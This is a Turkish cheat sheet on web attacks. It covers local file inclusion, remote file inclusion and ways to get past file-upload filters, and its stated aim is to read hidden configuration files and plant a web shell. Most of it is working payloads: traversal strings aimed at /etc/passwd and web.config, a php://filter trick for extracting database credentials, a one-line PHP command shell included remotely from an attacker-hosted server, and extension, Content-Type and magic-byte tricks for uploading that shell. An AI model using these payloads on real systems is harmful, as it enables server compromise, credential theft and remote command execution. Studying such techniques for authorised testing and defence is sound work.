# 📂 LFI, RFI ve File Upload Bypass

**Amaç:** Web sunucusunun dosya okuma veya dosya yükleme mekanizmalarındaki hataları kullanarak sistemdeki gizli yapılandırma dosyalarını okumak ve sunucuya kendi zararlı kabuğumuzu (Web Shell) yüklemek.

---

## 1. Local File Inclusion (LFI - Yerel Dosya Dahil Etme)

URL'de dosya adı alan parametrelerin (`?page=hakkimizda.php`, `?file=rapor.pdf`) filtrelenmemesi sonucu sunucudaki hassas dosyaları okuma zafiyetidir.

### Temel LFI Payload'ları (Directory Traversal)
```text
../../../../../../../../etc/passwd
....//....//....//....//etc/passwd
/etc/passwd%00
```

**Windows Hedeflerde Kontrol Edilecek Dosyalar:**
```text
../../../../../../../../Windows/win.ini
../../../../../../../../inetpub/wwwroot/web.config
```

### PHP Wrapper ile Kaynak Kod Okuma
PHP dosyaları normalde çalıştırıldığı için kaynak kodları görünmez. `php://filter` kullanarak dosyayı Base64 formatında ekrana bastırıp arka plandaki veritabanı şifrelerini (`config.php` vb.) okuyabilirsin:
```text
?page=php://filter/convert.base64-encode/resource=config
```
*(Çıkan Base64 metnini terminalde `echo "<METIN>" | base64 -d` komutuyla çöz.)*

---

## 2. Remote File Inclusion (RFI - Uzaktan Dosya Dahil Etme)

Sunucunun dışarıdaki bir URL'den dosya çekip çalıştırmasına izin vermesi durumudur. Kendi makinende zararlı bir PHP dosyası barındırıp hedefe çalıştırtabilirsin:

```bash
# 1. Kendi makinende shell.php oluştur ve HTTP sunucusu aç:
echo '<?php system($_GET["cmd"]); ?>' > shell.php
python3 -m http.server 80
```
```text
# 2. Hedef URL üzerinden kendi dosyanı çağır ve komut çalıştır:
http://<HEDEF_IP>/index.php?page=http://<SALDIRGAN_IP>/shell.php&cmd=id
```

---

## 3. File Upload (Dosya Yükleme) Bypass Teknikleri

Profil fotoğrafı veya belge yükleme alanlarında sadece resim (`.jpg`, `.png`) kabul eden filtreleri atlatıp `.php` Web Shell yükleme yöntemleri:

1. **Uzantı Değiştirme (Alternative Extensions):**
   `.php` engelliyse sunucunun çalıştırabileceği diğer uzantıları dene:
   `.php5`, `.phtml`, `.phar`, `.php7`, `.pht`
2. **Çift Uzantı (Double Extension):**
   `shell.php.jpg` veya `shell.jpg.php`
3. **Content-Type Manipülasyonu (Burp Suite ile):**
   Dosyayı yüklerken araya Burp Suite ile gir ve istekteki `Content-Type: application/x-php` başlığını **`Content-Type: image/jpeg`** olarak değiştir.
4. **Magic Bytes (Dosya İmzası) Ekleme:**
   Sunucu dosyanın ilk baytlarına bakıyorsa `shell.php` dosyasının en başına GIF imzası ekleyerek resmi taklit et:
   ```php
   GIF89a;
   <?php system($_GET['cmd']); ?>
   ```